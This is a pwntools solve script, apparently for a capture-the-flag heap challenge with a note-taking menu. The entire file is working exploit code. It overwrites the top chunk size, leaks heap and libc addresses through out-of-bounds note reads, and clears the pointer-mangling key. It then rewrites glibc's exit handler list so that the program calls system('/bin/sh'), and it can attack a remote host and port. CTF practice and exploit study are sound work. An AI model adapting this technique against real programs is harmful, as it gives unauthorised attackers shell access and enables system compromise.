from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./challenge_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

rol = lambda val, r_bits, max_bits: \
    (val << r_bits%max_bits) & (2**max_bits-1) | \
    ((val & (2**max_bits-1)) >> (max_bits-(r_bits%max_bits)))

def encrypt(v, key):
    return p(rol(v ^ key, 0x11, 64))

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sl(_data):
    chall.sendline(_data)

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def create_note():
    sla(b'> ', b'1')

def read_note(idx):
    sla(b'> ', b'2')
    sla(b'Index: ', str(idx).encode())

def write_note(idx, data):
    sla(b'> ', b'3')
    sla(B'Index: ', str(idx).encode())
    sl(data)

def set_addr(addr, magic = 0xdeadbeef):
    payload = p(0x41) * (0x30 >> 3)
    payload += p(1)
    payload += p(addr)
    write_note(magic, payload)

def main():
    create_note()
    payload = p(0x21) * (0x20 >> 3)
    payload += p(0x20)
    payload += p(0xd30)
    log.info("Overwrite top chunk size")
    pause()
    write_note(0, payload)
    sla(b'> ', b'0' * 0xe00)
    log.info("Top chunk size overwritten")
    pause()
    create_note()
    create_note()
    log.info("Leak heap address by read note 1")
    pause()
    read_note(1)
    leak_heap = int.from_bytes(chall.recvline()[:-1], 'little')
    log.info(f'Heap leak: {hex(leak_heap)}')
    target = leak_heap + 0x88
    payload = p(0x41) * (0x30 >> 3)
    payload += p(1)
    payload += p(target)
    write_note(0, payload)
    pause()
    log.info(f"Leak libc address by read note {0xc91}")
    pause()
    read_note(0xc91)
    libc.address = int.from_bytes(chall.recvline()[:-1], 'little') - 0x203b20
    log.info(f'Libc address: {hex(libc.address)}')
    pause()
    leak_heap -= 0x2d0
    set_addr(leak_heap + 8, 0)
    write_note(0x291, p(0) * (0x280 >> 3) + p(0x41) + p(0xdeadbeef)[:4])
    log.info(f"Key address: {hex(libc.address - 0x2890)}")
    log.info(f"Exitfuncs address: {hex(libc.address + 0x204fc0)}")
    log.info("Exitfuncs structure:")
    log.info(f"#############  next | count  | type (cxa) | addr                                    | arg               | not used")
    log.info(f"onexit_fun =  p(0) + p(1)  +  p(4)       + encrypt({hex(libc.sym['system'])}, key) + p(&'/bin/sh')     + p(0)")
    log.info(f"Overwrite exitfuncs")
    pause()
    set_addr(libc.address - 0x28a0)
    write_note(0, p(0))
    set_addr(libc.address + 0x204fb8)
    payload = p(1) + p(4) + encrypt(libc.sym['system'], 0) + p(next(libc.search(b'/bin/sh\x00'))) + p(0)
    write_note(0, payload)
    log.info("Exitfuncs overwritten")
    check()

if __name__ == "__main__":
    main()
